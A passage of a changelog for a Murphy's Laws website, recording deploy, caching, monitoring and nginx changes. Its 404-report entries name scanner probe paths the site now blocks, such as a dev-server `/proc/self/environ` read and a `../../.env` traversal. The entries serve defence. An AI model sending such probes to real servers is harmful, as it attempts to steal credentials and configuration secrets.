  `--max-delete-fraction <0 to 1>` (look at a `--dry-run` first); the deploy never passes it. All directories are
  planned before the first deletion, and only regular files outside `assets/` are read (a named pipe would block it;
  a dangling link among the text files stops the run, which deletes nothing). A name counts as mentioned whatever its
  extension (`.mp3`, `.eot`) and however it is written (`logo@2x-HASH.webp`, a name with a space, written out or as `%20`), and kept SVG,
  JSON and HTML files in `assets/` are traced like scripts, so none of these depends on the 30-day
  rule. `--dry-run` reports without deleting, a second run finds nothing, and a file that cannot be deleted is named
  and counted (exit code 3) without stopping the rest. The deploy only warns, with a plain `WARNING:` line in the
  deploy log that has the exit code, when the script does not complete (it is cut off after 180 seconds): it never
  blocks a release. Tests cover the keep rules, the age limit to the millisecond, each abort, the deletion failures,
  the new flag and the deploy wiring; the script reaches 100% line and branch coverage in its own test file (the
  backend coverage gate only covers `src/`). The deploy step's pruning block is also run as written, with stand-ins
  for `sudo` and `timeout`, against throwaway staging and web-root copies in `scripts/deploy-workflow.test.ts`:
  stale files go from both, and a missing access log, a failed safety check, a `node` that exits 127 (as a missing
  one does) or a crashing script (exit 1, 3 or 127) only warn while the deploy goes on. The script also starts when it
  is reached through a symbolic link (its entry-point check, `isEntryPoint`, compares real paths and, like `runCli`
  and `run`, is tested in-process; only the one line that applies the exit code is excluded from coverage). A file whose
  name has a space or another escaped character is also kept when the access log shows it requested, because the logged
  path is read both as written (`my%20file.png`) and decoded once.
  Root bumped to `2.6.237` and backend to `2.3.90`.
- The root scripts tests (`scripts/*.test.ts`, `npm run test:scripts`) now run in CI on every pull request and every
  push to `main`. Only four of them (the workflow and lockfile contract tests) ran before, so a fixture dated 2026-10-10
  went stale on 2026-11-09 (the metrics analyzers only read the last 30 days) and failed unnoticed for days. They run in
  the `Root checks` workflow (`lockfile-sync.yml`, no path filter; the suite itself takes about 20 seconds) as a new
  `Scripts tests` job next to `Lockfile versions`; the `lockfile-sync` check that the repository already requires is now
  reported by a gate job that needs both, so a failing scripts test blocks the merge without any change to the
  repository ruleset. The job installs `bc` (the cost report script needs it, the runner image may not have it, the
  server does), retrying the apt mirror three times with every apt call bounded and the failing exit status reported,
  and `npm run ci` runs the suite too. A newer push to a pull request cancels the older run, but a run on `main` has a
  group of its own and is never cancelled by the next merge. The workflow contract tests that `lockfile-sync` used to
  run by name are part of the suite, and a new `lockfile-sync-workflow.test.ts` pins the triggers, runs the gate script
  and the `bc` step against every outcome, forbids the common ways of swallowing or skipping a failure, and pins the
  required check name. Root bumped to `2.6.233`.
- The web app now samples every Sentry transaction for the performance measurement window: `tracesSampleRate` in
  `web/src/main.ts` goes from `0.1` to `1.0`. Only about 9 pageloads a day were being sampled, too few for the
  scheduled performance reports of 2026-11-15 and 2026-11-19, and traffic is small, so the Sentry quota cost of 100% is
  expected to be trivial. The rate applies to the pageload and navigation transactions the browser tracing integration
  creates. A new test (`web/tests/sentry-sampling.test.ts`) pins the rate in the source of `main.ts`, which is the entry
  point and cannot be imported in a unit test. The backend's `initSentry` is unchanged: its own rate stays `0.1`.
  `TODO.md` gets an item to revisit the web rate after the 2026-11-19 report. Web bumped to `3.4.117`; root to `2.6.232`.
- The early Law of the Day request is bounded to one shared 10 s window and its failures are reported. A dead or hung
  API now reaches the error card about 10 s after the page started, not about 20 s. The early request and the app's own
  request share one 10 s window that begins when the early request starts: the app waits for the early request only
  until that window ends, even if its promise never settles, and its own fallback request gets what is left of it
  (`max(0, 10 s - elapsed)`, never more than 10 s, passed to `fetchAPI` as `timeoutMs` and also enforced with a timer, so
  it holds without `AbortController`). If the early request timed out, or ran out the clock, nothing is left and the app
  goes straight to the error card with no second try; a request that failed quickly (503, network, parse or shape error)
  leaves nearly the whole window, so the fallback request stays useful. The error card's button and a page without an
  early request still get a full 10 s. Where a slow bundle arrives after the window has ended there is no fallback
  request either, only the error card, whose button fetches again. The inline script also bounds its
  request with its own timer, which covers browsers that have `fetch` but no `AbortController` (there it had no timeout
  at all). A failure is no longer invisible: the script records why on
  `window.__earlyLawOfDay.error` (the HTTP status, `timeout`, `abort`, `network` (including a connection lost while the
  body is read), `parse`, `shape`, `error` (including a `fetch` that throws before any request is made) or `paint`)
  while its promise still never rejects, so nothing reaches the unhandled-rejection banner: it resolves to `null`, or to
  the law when only the paint failed. When the app falls back, adopts a law whose early paint failed, or drops an early
  result (another API than the app uses, older than a minute, or started before the last vote), it adds a Sentry
  breadcrumb and, except for the outcomes it already treats as noise (`timeout`, `abort`, `network`, `stale`, `voted`),
  sends one warning message. A throwing paint (also inside the `readystatechange` listener, or while scheduling it) is
  caught and recorded instead of reaching the error banner, and the law and the
  promise are settled in one step, so they cannot disagree. The script is skipped on legacy `/#/...` hash routes, which
  the router rewrites to another path (a bare `/#/` still runs it). The build now fails when `__API_BASE_URL__` survives in `dist/index.html`, in `404.html`
  or in any generated page checked by the SSG (a missing `earlyApiBasePlugin`), and the prerender e2e spec asserts that the
  page requests exactly `<origin>/api/v1/law-of-day` once, and the app makes no second request (its `**/api/**` mock used to
  answer a wrong URL as well). New tests run the real inline script and then the app's `peekEarlyLawOfTheDay`,
  `consumeEarlyLawOfTheDay` and `fetchLawOfTheDay` against it, for the same origin and for a configured
  `VITE_API_URL`, and cover every failure reason, a hung body, a late answer after the timeout, and a failing paint. Comment
  fixes: the index.html comment now cites the measured real-user P75 LCP of 13.4 s, the 60 s adoption window is documented
  as a bound on staleness only (a result inside it is used even across midnight UTC), and `peekEarlyLawOfTheDay` documents
  when it returns null. `web/DESIGN.md` records the layout contract between the prerendered home skeleton and the app's
  Search the Archive card and Law of the Day zone, with the e2e guard that enforces it. The Law of the Day error path in
  the home view now goes through the same `onDailyLawShown` helper as the success path. The fresh fetch for a minute
  after a vote is unchanged: the early script and the app's own fallback request (with its shorter window) both still send
  `cache: 'no-cache'` inside that minute, and `fetchAPI` takes the cache mode and the timeout as one options object.
  Web bumped to `3.4.116`; root to `2.6.228`.
- Scripts and stylesheets without a content hash are no longer cached for a year. `nginx.conf` applied its one-year rule
  (`Expires` in 2027 plus `Cache-Control: max-age=31536000` and `public, no-transform`) to every `.js`, `.css` and image
  file, so `/sw.js`, `/offline.js` and `/styles/*` (including `variables.css`, which every build regenerates) kept their
  URL while their content changed. Browsers already skip the HTTP cache when they check `/sw.js` itself, so the files that
  could really stay stale were `/offline.js` and the stylesheets, which the service worker's precache also reads through
  the HTTP cache. They now send a single `Cache-Control: no-cache` (stored, but revalidated before each use; the `ETag`
  makes that a `304` with no body), as do `/manifest.webmanifest`, `/robots.txt`, `/sitemap.xml` and
  `/image-sitemap.xml` (which sent no `Cache-Control` before). Any `.js` or `.css` file without a content hash gets this
  by default, so a future unhashed script is safe. Hashed assets stay `immutable` and the images keep their one-year
  lifetime (images rarely change; a changed one can stay stale in browsers for a long time). Checked in an
  nginx 1.24 container for every file class with `nginx -t` and `curl -I`;
  `web/tests/nginx-performance.test.ts` models the location precedence and pins the headers of each class, and
  `shared/docs/DEPLOYMENT.md` has the table and how to repeat the check. The manifest is still served as
  `application/octet-stream` and the pages still send no `Cache-Control` (both in `TODO.md`).
  The service worker's precache now bypasses the HTTP cache (`cache: 'reload'`) for the unhashed scripts, stylesheets
  and the manifest. Returning visitors already hold `/offline.js` and `/styles/*` in their HTTP cache with a one-year
  lifetime from earlier fetches, and `Cache.addAll` reads through that cache, so a new worker would have precached the
  old copies and kept them stale for up to a year. This is a one-time transition: those cached copies are refreshed at
  the next service worker install, and from then on the `no-cache` header keeps them current. Hashed bundles and
  images are still precached through the HTTP cache, so an install does not download them again. Web bumped to
  `3.4.114`; root to `2.6.226`.
- The deploy now stops when nginx rejects the new configuration. Its nginx step ran
  `sudo nginx -t && sudo systemctl reload nginx`, and under `set -e` a failure in an `&&` list that is not its last
  command does not stop the script, so a rejected `nginx.conf` stayed in `sites-available` while the deploy went on
  (migrations, PM2 restart) and reported success, and the next reload or restart could not load the file. The step
  now keeps the previous site file (or notes that there was none), installs the new one and runs `nginx -t` in one
  condition, restores the previous file when either fails, does not reload, and fails the deploy; a backup or restore
  that cannot be made fails it loudly instead of being ignored. A test runs that part of the deploy script with
  stand-ins for `sudo`, `nginx`, `systemctl`, `cp` and `mktemp` (accepted configuration, rejected one with and without
  a previous file, a backup that cannot be made, an install that fails). `backend/scripts/deploy.ts`
  (`npm run deploy`) has the same `&&` pattern: it fails there too but leaves the rejected file in place, and is
  unchanged. `shared/docs/DEPLOYMENT.md` describes the behavior.
  Root bumped to `2.6.224`.
- `GET /api/v1/law-of-day` now sends `Cache-Control: public, max-age=N` with a 200, so a browser or shared cache can
  reuse the response and repeat visits and the early home page request cost less. N is the lesser of 60 and the whole
  seconds left in the UTC day the law was featured on, so a cached response never outlives 00:00 UTC, when the next law
  is chosen (the last second sends `max-age=0`). There is no `stale-while-revalidate`, which would let a cache serve
  yesterday's law after midnight. The response also sends `Vary: Origin`, because the CORS origin it echoes depends on
  the request's Origin when `ALLOWED_ORIGINS` is a list. The 404 and error responses send no `Cache-Control`. The vote
  counts in the law can now be up to 60 seconds old, and a law rejected by a moderator can show for up to 60 seconds
  more. The body is unchanged. The OpenAPI spec and API docs describe the headers. Backend bumped to `2.3.86`, root to
  `2.6.222`.
- The Law of the Day is fetched fresh, not from the HTTP cache, for a minute after the visitor votes, so the card cannot
  show a count that leaves out the vote next to a voted highlight now that the API response is cacheable for up to 60
  seconds. Casting or removing a vote stores its time in `localStorage` (`murphy_last_vote_at`, `utils/recent-vote.ts`).
  `fetchLawOfTheDay` then requests with `cache: 'no-cache'` while the vote is under a minute old, the early inline
  script in `index.html` (ES5) does the same when a reload starts it inside that minute, and an early result that was
  requested before the last vote is no longer adopted, so a visit that went from the home page to a law page, voted
  there and came back refetches. Storage errors are ignored (the cache then just ages out), and a stored value that is
  not a time, or is far ahead of the clock, is ignored rather than bypassing the cache for good. The iOS app's
  law-of-day request now uses `.reloadIgnoringLocalCacheData` (a `cachePolicy` parameter on `APIService.request`), so
  `URLSession` no longer answers a pull-to-refresh after a vote from the 60 second cache. The Android app's OkHttp
  client has no cache, and the SDK, CLI and MCP server use Node `fetch`, which has none, so they always ask the server.
  Web bumped to `3.4.112`; iOS to `1.2.13 (29)`; root to `2.6.223`.
- The footer ad and Google Analytics (gtag) no longer start on the visitor's first click, key press or scroll (the slow
  "Email address" key press in Sentry's INP samples). The footer ad now loads once the page has loaded and the browser
  is idle (`requestIdleCallback` with a 3 s bound, a 3 s timer in Safari), and still also when the footer nears the
  viewport. gtag, which already had an idle fallback, now loads on whichever comes first: `load` followed by an idle
  moment (same 3 s bound), or a 5 s ceiling from the moment the app starts, so a visitor who leaves before a late `load`
  is still counted. The existing guards stay (canonical host, Kindle, `hideAds`, minimum content re-checked when the idle
  callback fires, `adslot:init`), and a callback that fires after navigation replaced the footer does nothing. The ad is
  scheduled only on a first full page load, as before: on in-app navigations, and when the app renders after `load`, the
  router has already cleared the page, so there is no `<main>` while the footer is built and it schedules nothing.
  Trade-offs: the ad now loads for every visitor who finishes loading the page, including ones who never interact (bots,
  bounces, Lighthouse), so ad requests can rise, the 50 ms `ensureAdsense` poll runs for all of them, and on hosts other
  than `murphys-laws.com` the empty ad shell now appears after load without any interaction. The ad slot reserves no
  space, so an idle-timed ad on a short page can count as layout shift, where a shift right after a click was excluded.
  An idle callback with a timeout can still fire on a busy thread, and gtag already loaded on idle before, so the INP
  benefit is unproven (the outlier was one session). Tests replace the interaction triggers with an idle queue and pin the
  3 s and 5 s bounds.
  Web bumped to `3.4.111`; root to `2.6.220`.
- The home page no longer waits for the app bundle before it can show the Law of the Day, the element that was the
  largest contentful paint on `/` (real-user P75 LCP 13.4 s, always `a.lod-link`). A small inline script in `index.html`,
  placed before the stylesheet, requests `/api/v1/law-of-day` as soon as the HTML arrives and paints the law into the
  prerendered zone when the page is parsed. The request goes to the API the app is built for (the build puts
  `VITE_API_URL` into the script; same origin when unset), and the bundle adopts the response (no second request, no
  spinner) only if it came from the URL the app itself would request; otherwise, or if the early request failed or is
  older than a minute, it makes its own request. The prerendered home page now matches
  what the app renders so the first paint is also the last largest paint: `<main>` no longer adds a second container
  (the prerendered page was 32 px narrower, so the quote wrapped differently and the app's later render was a larger
  element that moved LCP back to the bundle's render time), the Search the Archive card is one shared string
  (`views/home-archive-search.ts`) used by the app and the build, and the Law of the Day zone has the app's reserved
  height and title. The no-JavaScript card and the search form still work. Measured in Chrome with the production build
  under CPU and network throttling: LCP 0.6 s instead of 1.2 s (150 ms RTT, 1.6 Mbps, 4x CPU) and 1.1 s instead of 2.1 s
  (300 ms RTT, 0.8 Mbps, 6x CPU), a single LCP entry, CLS 0. Tests run the inline script from `index.html` (home only,
  never rejects, 10 s timeout, paints text as text) and check its markup against the component's for every attribution
  shape. Two guards keep the prerendered and app layouts together: a unit test compares the prerendered home skeleton
  with the app's, and a Playwright spec (`e2e/prerender-law-of-day.spec.ts`, run against the production build, which the
  e2e CI job now builds first) checks at four phone and desktop sizes, for short, medium, long and titled
  (multi-attribution) laws, that the early quote has the app quote's x, width and height, is never lower, and is the last LCP entry.
  Web bumped to `3.4.110`; root to `2.6.219`.
- Both deploy paths (`npm run deploy` and the Deploy to Production workflow) now run
  `backend/scripts/verify-installed-dependencies.mjs` right after `npm ci`. It resolves every runtime dependency in
  `backend/package.json` the way an ESM `import` does, checks that the file it resolves to exists (an `exports` map
  makes `import.meta.resolve` return a URL without looking for the file), and stops the deploy, naming each package it cannot find, before
  the migrations and the restart. An install that exits 0 but leaves a package without its entry file (the broken
  `nodemailer` that crashed the health check on Nov 8 and Nov 11) now fails the deploy instead of the monitoring.
  Tests run the script against good, missing and entry-less packages and pin its place in both deploy paths (a renamed
  or removed anchor line fails them instead of passing the ordering check).
  Root bumped to `2.6.211`.
- The Web CI e2e job no longer hangs or fails on a slow apt mirror. It has a 20-minute limit, installs only chromium
  (the one browser the suite uses) with up to three attempts for the system packages and the download, caches the browser
  by Playwright version, and uploads the screenshots and videos of failed tests. A newer push to a pull request now
  cancels the older Web CI run; runs on main always finish. A contract test covers these settings. Root bumped to `2.6.207`.
- Advanced Search no longer changes the page when a category is picked; choose a category and press Search.
- Removed the category helper text under the Category dropdown.
- Compression and HTTP/2 (nginx 1.24 on the droplet). nginx now compresses CSS, JavaScript, JSON, XML, SVG and plain
  text (`gzip_types` was at its default, text/html only, so the 559 KB main bundle and the 119 KB stylesheet went out
  uncompressed even to clients that asked for gzip) and sends `Vary: Accept-Encoding`. `npm run build` now ends with
  `web/scripts/precompress-assets.ts`, which writes `.gz` (level 9) and `.br` (quality 11) copies of the JS, CSS and SVG files under
  `web/dist/assets/`; nginx serves the `.gz` copies with `gzip_static`, so the 1 vCPU server compresses nothing for
  them (measured on the real files: 559 KB to 173 KB gzip and 144 KB brotli, 119 KB to 18 KB gzip and 15 KB brotli).
  Brotli was left off at first: its nginx module was not installed on the server and an unknown directive would fail
  `nginx -t` during the deploy (the first entry of this section enables it). Content-hashed files under `/assets/` now carry one
  `Cache-Control: public, max-age=31536000, immutable` header instead of two (`max-age=31536000` from `expires` plus
  `public, no-transform`) and no longer an `Expires` header; the other static files keep their current headers. Both TLS server blocks now
  `listen 443 ssl http2;`. Checked against nginx 1.24.0 with a self-signed certificate: ALPN selects h2, `return 444`
  ends that request without a response and logs `"GET /x HTTP/2.0" 444` to scanner.log, which the
  `nginx-scanner` fail2ban filter (checked with `fail2ban-regex` 1.0.2) still counts, and plain HTTP sent to the
  TLS port still ends in a 444 logged to scanner.log. Tests pin the compression, caching and HTTP/2 directives.
  Root bumped to `2.6.218` and web to `3.4.109`.
- A second access log, `/var/log/nginx/access_timed.log`, written beside the unchanged combined access log with
  `$request_time`, `$upstream_response_time`, `$upstream_connect_time` and the protocol (`rt=`, `urt=`, `uct=`,
  `proto=`). Until now server time could not be read from the logs. Nothing parses it, and the existing
  `/var/log/nginx/*.log` logrotate rule covers it.

### Fixed

- `backend/scripts/run-cron-job.sh` now writes `<job>: command not found: <command>` to the job log (exit 127) when the
  command does not exist. What was wrong: with `timeout` from the uutils coreutils of the Ubuntu 26.04 runner image, a missing command
  is reported without its name, so the log did not say what failed and `backend/tests/scripts/run-cron-job.test.ts`
  ("logs and alerts when the command does not exist") failed in CI on this PR (it passed on `main` on the older image).
  Backend bumped to `2.3.107`; root to `2.6.276`.
- Daily 404 report of 15 November 2026 (16 requests in the 404 list; the report showed 10, and the other 6 were found in
  the access log, plus the later 404s of the same day): `/js/lib/ckeditor/ckeditor.js` (a script-library sweep from one
  address, with `/_`, `/pendo.js` and `/plugin.js`) is now dropped (`444`, logged to `scanner.log`) by a `ckeditor` path
  segment pattern, so `/law/ckeditor-tips` and `/browse?q=ckeditor` still pass. Left alone on purpose: MCPCensus
  discovery probes (`/mcp`, `/.well-known/mcp*`, `/AGENTS.md`), Infrawatch (`/mcp`, `/sse`, `/api/mcp`), `agentwebmap-bot`
  asking for `llms.txt` at other places (`/.well-known/`, `/developers/`, `/api/`; the file is `/llms.txt`),
  `/app-ads.txt` (the iOS and Android apps carry no ad SDK, so there is no app-ads file to publish), `/api/documentation`
  (the API spec is `/api/v1/openapi.json`; a bare-agent visitor, not blocked in case it is a person), hidden source maps
  (`/assets/*.js.map`; the build deletes them after upload), `/api/v1/laws/249` (no such law; the API answers 404), a stale
  `/assets/index.es-DVrHL939.js`, random-token probes from CensysInspect and `pathscan`, and guest-post page guesses
  (`/blog`, `/write-for-us`), and `/_`, `/pendo.js` and `/plugin.js` from the same sweep (the site serves none of them, and
  nothing in them is an exploit). Web bumped to `3.4.135`; root to `2.6.275`.
- Daily 404 report of 14 November 2026 (15 requests in the 404 list; the report showed 12 and the other 3 were found in
  the access log: `/mcp`, `/api/mcp` and a FortiGate probe, `/remote/login`): more scanner probes are dropped and one
  old backlink is redirected. Dropped (`444`, logged to `scanner.log`): `/login` and `/status` at the root (guessed pages;
  the site has no visitor login or status page, and they were asked for on many days by changing addresses),
  `/remote/login` (FortiGate SSL-VPN), `/sdk/vimServiceVersions.xml` (VMware vSphere, 2 addresses), `/mics/api/...`
  (MobileIron Sentry, a `POST` from 4 addresses in 11 days), `/?rest_route=...` (WordPress REST API) and the
  `wp2shell-rce` user agent, which sent `POST /?rest_route=/batch/v1` (the `POST /` rule does not match a request with a
  query string). They are anchored at the root (`/login` and `/status` as exact names, `/sdk/vimServiceVersions.xml` and `/mics/api/` as prefixes, `rest_route` only in the root query string), so `/api/status`, `/law/login`, `/sdk` and a
  search such as `/browse?q=login` still pass. `/Murphy/Murphy-true.html` (capital M, browsers from three addresses in a
  week) now redirects to `/origin-story` like `/murphy/murphy-true.html`; locations are case-sensitive, so neither the
  lower-case rule nor the `/murphy/` 410 matched it. Left alone on purpose: `/sellers.json` (ad-network crawlers; we publish
  `ads.txt` but a seller list is the ad network's file), `/news-sitemap.xml` and `/sitemap-news.xml` (a news sitemap is not
  the flat `sitemap.xml`, so no redirect), `/sse`, `/mcp` and `/api/mcp` (MCP discovery from Infrawatch; the MCP server is
  stdio-only), CensysInspect's random-token canaries (`/rco_bau2q`, `/n790b4n1qkd76k8b6`), `OPTIONS /`, and two `499` API
  requests from YouBot (the client closed the connection; not a 404).
  Web bumped to `3.4.134`; root to `2.6.274`.
- The daily report could name a Law of the Day that visitors never saw (issue #356). `render-daily-report.ts` read the
  day's law from `law_of_the_day_history` with `LIMIT 1` and no `ORDER BY`, and did not check that the law is still
  published. The table only has `UNIQUE(law_id, featured_date)`, so a day can have two rows (a pick that was
  unpublished and replaced the same day), and which one the report printed was unspecified: it could be the rejected
  law. The query now uses the same rule as `LawsService.findFeaturedLawId`, which decides what the API serves for a
  recorded day: the newest history row (`ORDER BY lod.rowid DESC`) whose law has `status = 'published'`. When no
  published law is recorded for the day the report still says "No law of the day set for <date>". The tests run the
  report's real query against a database built from the migrations: two rows for one day (the newest wins, even when
  its law has the lower id), three rows recorded out of id order (the newest wins, not the first, lowest or highest
  id), an unpublished pick recorded before and after its replacement, an unpublished-only day, a row for another day,
  and an empty day. The other half of #356, the out-of-date `fetchLawOfTheDay` doc comment, shipped
  with the web change for #347 (#361). Backend bumped to `2.3.97`; root to `2.6.259`.
- Starting the API server on a port that is already taken no longer reports a fatal `Error: listen EADDRINUSE` to
  Sentry from a development machine (issue JAVASCRIPT-1C, environment `development`). `startApiServer` had no `error`
  listener on the HTTP server, so the failed `listen` escaped as an uncaught exception, which the Sentry SDK captures
  as a fatal event before the process dies. It now listens for the server's `error` event. For `EADDRINUSE` it prints
  "Port N on HOST is already in use; stop the process that holds it or set PORT to another port"; then, outside
  production, it exits with code 1 and reports nothing. In production (`NODE_ENV=production`) it prints the same
  message and still throws the error, because a held port there means the API is down and Sentry should hear about it.
  Any other server error is thrown as before. The cause of the clash on the developer's machine is not known: `npm run
  dev` kills the holder of the port first (`predev`), so `npm start`, running `tsx` directly or a process that is not
  this server are likelier than a second `npm run dev:backend`. Tests in `api-server.test.ts` pin the exact message,
  the exit outside production, the rethrow in production and the rethrow of other errors, and the real server was run
  against an occupied port to check the message and the exit code. Backend bumped to `2.3.96`; root to `2.6.256`.
- The web test "gives the retry the whole 10 s when the early request failed at once" no longer fails now and then
  with 9999 where it expects 10000. It read the real clock: `setEarly()` stamps the early request's start with
  `Date.now()`, and the retry subtracts the time that has passed since from the 10 s window, so a tick of 1 ms between
  the two calls left 9999 ms. It failed once in the web CI `test-and-build` job and in two local pre-commit runs. The
  test now freezes the clock with fake timers, so the elapsed time is exactly 0 and the assertion is unchanged
  (`AbortSignal.timeout` called with `10_000`). Other tests that depended on the real clock are frozen the same way:
  "keeps the cache bypass on the retry..." asserted that the retry got more than 6000 and at most 7000 ms, and now
  asserts exactly 7000; and the `right after a vote` tests of the inline script, whose vote times are offsets from
  `Date.now()` (59 s ago must bypass the cache, and a stall of over a second under load could break that; 60 s ago, the
  boundary, now falls exactly on it instead of just past it). Verified by making `Date.now` advance by 1 ms on every
  call: the old test fails with 9999 and the new one passes, and `api.test.ts`, `early-law-of-day.test.ts` and
  `home.test.ts` passed 40 of 40 runs (and 20 of 20 with `--pool=threads`). No production code changed. Root bumped to
  `2.6.238` and web to `3.4.118`.
- `analyze-resource-peaks.sh` no longer skips the previous month's metrics file, or reads the current month's twice, on
  the days when the previous month is too short, and its 30-day cutoff is now UTC. It found the previous month with
  `date -d "1 month ago"`, which GNU date resolves to the current month when the day does not exist a month earlier (in
  a year that is not a leap year Mar 29 -> "Feb 29" -> Mar 1, and Mar 30 and 31 roll over too; in a leap year only Mar 30
  and 31; plus the 31st of May, July, October and December). On Mar 29 and 30 (only Mar 30 in a leap year) the peaks of
  the last days of February were left out of the 30-day window, and on all of those days the current month's file was
  listed twice, so its rows were counted double (`sampleCount`, "Total records analyzed"). The daily report runs the
  script only on the 15th, so this hit manual runs. The previous month is now worked out from the current month's
  number, which works the same with GNU and BSD `date`. The cutoff string was built with `date -d "-30 days"` and
  printed with a literal `Z`, but without `-u` it carried the local wall-clock time, while the CSV timestamps are UTC
  (`performance-tracker.sh` writes them with `date -u`); the 30-day window was shifted by the host's zone offset (up to
  14 hours, nothing on a host set to UTC). It now uses `date -u`, with the BSD form `date -u -v-30d` as the fallback.
  The month in the file name stays local, as the collector names the file with a local `date +%Y-%m`. The only other
  month arithmetic in the scripts is the "Next review" date (`+1 month`) of `cost-optimization-report.sh`, which the
  daily report runs on the 1st (UTC), so it is safe there on a host set to UTC; a manual run on the 29th to 31st can
  still roll over. `analyze-resource-peaks-month-boundary.test.ts` pins the days around month ends, leap years, the
  months 08 and 09, the year change, the `n8n` role, the file name's local month, and the cutoff in UTC, UTC+14 and
  UTC-11 with both GNU and BSD `date`, using a stand-in `date` that rolls months over the way GNU date does, honours
  `-u` and `TZ`, and fails the test on any call it does not understand. The peaks test in
  `operational-email-rendering.test.ts` asserts an exact sample count (`1`) again, which the entry below had to loosen
  until this fix. Root bumped to `2.6.234` and backend to `2.3.87`.
- The `analyze-resource-peaks --format json` test no longer fails once its fixture is a month old, and the
  `cost-optimization-report` one beside it no longer passes on a stale fixture. `scripts/operational-email-rendering.test.ts`
  wrote a metrics row dated `2026-10-10`, but `analyze-resource-peaks.sh` reads only the current and the previous month's
  CSV, and it and the capacity analyzer behind the cost report only count rows from the last 30 days, measured from the
  real clock. From 9 November 2026 the row fell outside the window, the script printed `{"sampleCount":0,"metrics":[]}` and
  the assertions failed. The cost test had kept passing because it accepted "Collecting baseline" whatever the sample
  count; it now asserts that decision and that exactly one sample is counted, and the peaks test asserts the sample count
  and one metric's value and timestamp. The fixture is dated one day before the test runs. The scripts are unchanged in
  this entry. The peaks test asserted at least one sample rather than exactly one at the time, because on day 29, 30 or
  31 of a month whose predecessor is shorter, `analyze-resource-peaks.sh` computed the previous month with
  `date -d "1 month ago"`, which landed in the current month, and read the same CSV twice; the entry above fixes the
  script and makes that count exact again. Root bumped to `2.6.231`.
- `health-check.sh` no longer sends a false "[CRITICAL] Frontend/API Error - HTTP" alert with an empty status for a
  healthy site (the Nov 12 10:16 UTC alerts). It passed `-w` to curl twice and curl keeps only the last, so the status
  code was never printed and the empty value never equalled `200`. It now reads the status and the time from one
  `-w`, and takes curl's own exit status (it read the status of `local`, always 0, so a real connection failure was
  never reported as "Down"). The "Down" log line and alert now include curl's error text (`-S`, first 300 bytes).
  The response time is worked out with shell arithmetic instead of `bc`, which a minimal host may not have: before,
  a missing `bc` made every response read as 0 ms and silenced the slow-response warning. If curl's timing cannot be
  read it is logged and shown as "unknown". Two failures of the check itself are no longer mistaken for the site:
  curl exiting 0 with no usable status raises "[CRITICAL] ... Check Failed", and a failed `mktemp` logs that the check
  was not run instead of reporting a "Down" site. The temporary file now goes under `$TMPDIR`. Tests run
  `check_http_endpoint` with a curl that, like the real one, honors only the last `-w` and prints its error text only
  with `-S`, and cover 200, other statuses, a failed connection, a slow response, sub-millisecond and unreadable
  timings, unusable curl output, `mktemp` failure, temporary-file cleanup and the alert cooldown.
  Backend bumped to `2.3.83`; root to `2.6.215`.
- Select dropdown carets are now inset from the border in every dropdown.
  Web bumped to `3.4.50`; root to `2.6.136`.

---

## [2.6.12] - 2026-08-11

### Fixed
- Preserved escaped HTML entities while highlighting raw search suggestions.
  Web bumped to `3.4.10`; root to `2.6.12`.

---

## [2.6.11] - 2026-08-11

### Fixed
- Hardened search suggestion rendering, trusted-client rate limiting, submitted-law
  visibility, transactional submissions, and related-law limit validation.
- Corrected law text entity rendering and restored backend test type checking.
  Backend bumped to `2.3.3`; web to `3.4.9`; MCP to `1.2.3`; root to `2.6.11`.
- Updated transitive dependencies to resolve all high-severity npm audit findings.
- Updated the MCP SDK and its Hono server dependency to resolve all remaining npm audit findings.

---

## [Unreleased]

### Added

- An email alert when a nightly cron job fails, and a flag in the daily report when one never ran (issues #348, #371 and
  #372). What was wrong: a failing Law of the Day, daily email or daily push job only wrote to a log file nobody reads,
  and a job that never started (cron down, the file ignored, a wrong path after a deploy) left no trace at all.
  `backend/scripts/run-cron-job.sh JOB_NAME COMMAND...` now starts every job: it runs the command from `backend/`,
  appends the output to `backend/logs/JOB_NAME.log`, stops it after `CRON_JOB_TIMEOUT` seconds (default 1800) when
  `timeout` exists, and records each run (start, end, exit status, last success, failures in a row) in
  `backend/logs/cron-state/JOB_NAME.state`. On a non-zero exit it mails an alert through `alert-email.sh` with the job
  name, the exit status and the last 20 log lines, on the 1st, 2nd, 4th, 8th... failure in a row so a persistent failure
  does not mail daily. The daily report has a `NIGHTLY CRON JOBS` section (`render-daily-report.ts`): the last run of
  each job, flagged critical when there is no successful run in the last 26 hours and as a warning when no run was ever
  recorded, with an at-a-glance line. The daily email and push schedule is now the repository file
  `backend/config/cron.d/murphys-laws-daily-notifications`, which the deploy installs (it was installed by hand on
  2026-11-13): `install-law-of-day-cron.sh` installs every `murphys-laws-*` file, all or nothing, and checks that each
  job runs a script of the release through `run-cron-job.sh`. The deploy warning (`deploy.yml` and `npm run deploy`) now
  says the cron schedules (Law of the Day, daily email and daily push) were not installed, one line each; the deploy script
  length test still passes. Tests: `run-cron-job.test.ts`, the installer and daily report tests, and
  `scripts/deploy-workflow.test.ts`; `DEPLOYMENT.md` and `DEPLOY-MONITORING.md` describe the alerting. Backend bumped to
  `2.3.103`, root to `2.6.269`.

### Fixed

- Daily 404 report of 21 November 2026 (31 requests in the 404 list; the 10 rows shown covered 21 of them, and the other 10 were found in the
  access log): `/@fs/proc/self/environ?raw??` and `/_nuxt/@fs/...` (a Vite/Nuxt dev-server file-read probe, with the `/@vite/client`
  and `/@id/...` hits of the same family), `/userfiles/x?path=../../.env` (a file-manager traversal probe whose `.env` sits in the
  query string), the root-level `/v1/users` guess and `HEAD /backup` (seven pairs from rotating cloud addresses with a forged
  self-referrer) are now dropped (`444`, logged to `scanner.log`) by anchored patterns, so `/api/v1/users`, `/law/backup`,
  `/browse?q=backup` and the real API still pass. Left alone on purpose: `/sellers.json` (an ad-tech crawler), `/collections/all.atom` and
  `/feed?post_type=product` (a feed crawler), the doubled `/assets/assets/index.es-<hash>.js` (a bot resolving our chunk names
  against the wrong folder; the hash changes with every build, so no exact redirect fits), Censys random strings, `/pendo.js`,
  `/plugin.js` and `/_`, MCP discovery (`/mcp`, `/sse`), `/category/robots.txt` (CriteoBot) and the one 499. Web bumped to `3.4.145`; root to `2.6.288`.
- The health monitor no longer counts or mails anything while the GitHub Actions deploy is under way. What was wrong:
  the earlier retry (2.6.269) pauses at most 90 seconds in total, and the mails of 2026-11-12 23:45 and 2026-11-13 11:15,
  20:55 and 21:55 UTC (`API returned status 502`) matched deploy runs, so a restart that outlasted the retries would
  still have mailed. The deploy's server-side script now writes `<pid> <time>` to `/var/tmp/murphys-deploy-in-progress`
  first (a failed write only warns), and an exit trap removes it and records the end time in
